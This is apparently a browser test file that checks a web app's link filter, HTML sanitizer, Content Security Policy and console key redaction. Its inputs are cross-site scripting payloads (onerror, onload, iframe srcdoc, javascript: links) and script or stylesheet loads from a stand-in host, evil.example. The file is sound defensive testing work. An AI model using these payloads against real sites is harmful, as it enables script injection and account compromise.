'use strict';
/* Phase 1 in a real browser (skipped when Playwright is not installed). */
const test = require('node:test'); const assert = require('node:assert');
const fs = require('fs'); const os = require('os'); const path = require('path');
let chromium = null; try { chromium = require('playwright').chromium; } catch (e) { try { chromium = require(require('child_process').execSync('npm root -g').toString().trim() + '/playwright').chromium; } catch (e2) { /* not installed */ } }
const { createServer, configFromEnv } = require('./helpers/server');

async function withPage(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pmp-')); const app = createServer(configFromEnv({}, { dataDir: dir, port: 0, sessionSecret: 'test-secret-test-secret-test-secret' }));
  await new Promise(ok => app.server.listen(0, '127.0.0.1', ok)); const port = app.server.address().port; app.cfg.baseUrl = 'http://127.0.0.1:' + port;
  const r = await fetch(app.cfg.baseUrl + '/auth/setup', { method: 'POST', headers: { 'content-type': 'application/json', origin: app.cfg.baseUrl }, body: JSON.stringify({ name: 'Pat', email: 'pat@x.org', password: 'correct horse battery' }) });
  const cookie = (r.headers.get('set-cookie') || '').split(';')[0]; const browser = await chromium.launch(); const ctx = await browser.newContext();
  await ctx.addCookies([{ name: cookie.split('=')[0], value: cookie.split('=').slice(1).join('='), url: app.cfg.baseUrl }]); const page = await ctx.newPage();
  const seen = { violations: [], errors: [] }; page.on('console', m => { if (/Content Security Policy|Refused to/i.test(m.text())) seen.violations.push(m.text()); }); page.on('pageerror', e => seen.errors.push(e.message));
  try { await page.goto(app.cfg.baseUrl + '/'); await page.waitForFunction(() => typeof pmpSanitize === 'function' && typeof safeUrl === 'function'); await fn(page, seen); } finally { await browser.close(); await new Promise(r2 => app.server.close(r2)); } }

test('a javascript: link is blocked', { skip: !chromium }, () => withPage(async page => {
  const r = await page.evaluate(() => ({ js: safeUrl('javascript:alert(1)'), tab: safeUrl('java\tscript:alert(1)'), data: safeUrl('data:text/html,x'), ok: safeUrl('https://a.example/x'), mail: safeUrl('mailto:a@b.c'),
    clean: pmpSanitize('<a href="javascript:alert(1)">x</a><a href="https://a.example">y</a>'), jira: typeof jiraLink === 'function' ? jiraLink('ABC-1') : '' }));
  assert.strictEqual(r.js, ''); assert.strictEqual(r.tab, ''); assert.strictEqual(r.data, ''); assert.strictEqual(r.ok, 'https://a.example/x'); assert.strictEqual(r.mail, 'mailto:a@b.c');
  assert.ok(!/javascript:/i.test(r.clean) && /https:\/\/a\.example/.test(r.clean)); }));

test('an <img onerror> in pasted Confluence HTML does not run', { skip: !chromium }, () => withPage(async (page, seen) => {
  const r = await page.evaluate(async () => { window.__pwn = 0; const bad = '<p>ok</p><img src=x onerror="window.__pwn=1"><svg onload="window.__pwn=2"></svg><iframe srcdoc="<script>parent.__pwn=3</script>"></iframe><script>window.__pwn=4</script><a href="javascript:window.__pwn=5" onclick="window.__pwn=6">l</a><style>@import url(https://evil.example/x.css)</style>';
    const cleaned = typeof v2cfClean === 'function' ? v2cfClean(bad) : pmpSanitize(bad); const box = document.createElement('div'); box.innerHTML = cleaned; document.body.appendChild(box); pmpInert(bad); await new Promise(r2 => setTimeout(r2, 400));
    return { pwn: window.__pwn, cleaned, usedV2cf: typeof v2cfClean === 'function' }; });
  assert.strictEqual(r.pwn, 0, 'nothing ran: ' + r.cleaned); assert.ok(!/onerror|onload|onclick|<script|<iframe|javascript:|@import|<style/i.test(r.cleaned), r.cleaned); assert.match(r.cleaned, /<p>ok<\/p>/); }));

test('a CSP violation shows up when a test injects an outside script', { skip: !chromium }, () => withPage(async (page, seen) => {
  await page.evaluate(() => { const s = document.createElement('script'); s.src = 'https://evil.example/x.js'; document.head.appendChild(s); const i = document.createElement('script'); i.textContent = 'window.__inline=1'; document.head.appendChild(i); });
  await page.waitForTimeout(600); assert.ok(seen.violations.length >= 1, 'a violation was reported'); assert.ok(seen.violations.some(v => /evil\.example|inline/i.test(v)), seen.violations.join('|'));
  assert.strictEqual(await page.evaluate(() => window.__inline || 0), 0, 'the inline script did not run'); }));

test('console.error does not print a key', { skip: !chromium }, () => withPage(async page => {
  const logs = []; page.on('console', m => logs.push(m.text()));
  await page.evaluate(() => { console.error('call failed with key sk-ant-abcdefghijklmnop1234 and Bearer abcdefghijklmnopqrstuvwxyz'); console.error(new Error('token sk-abcdefghijklmnop5678')); }); await page.waitForTimeout(200);
  const all = logs.join('\n'); assert.ok(!/sk-ant-abcdefghijklmnop1234|abcdefghijklmnopqrstuvwxyz|sk-abcdefghijklmnop5678/.test(all), all); }));
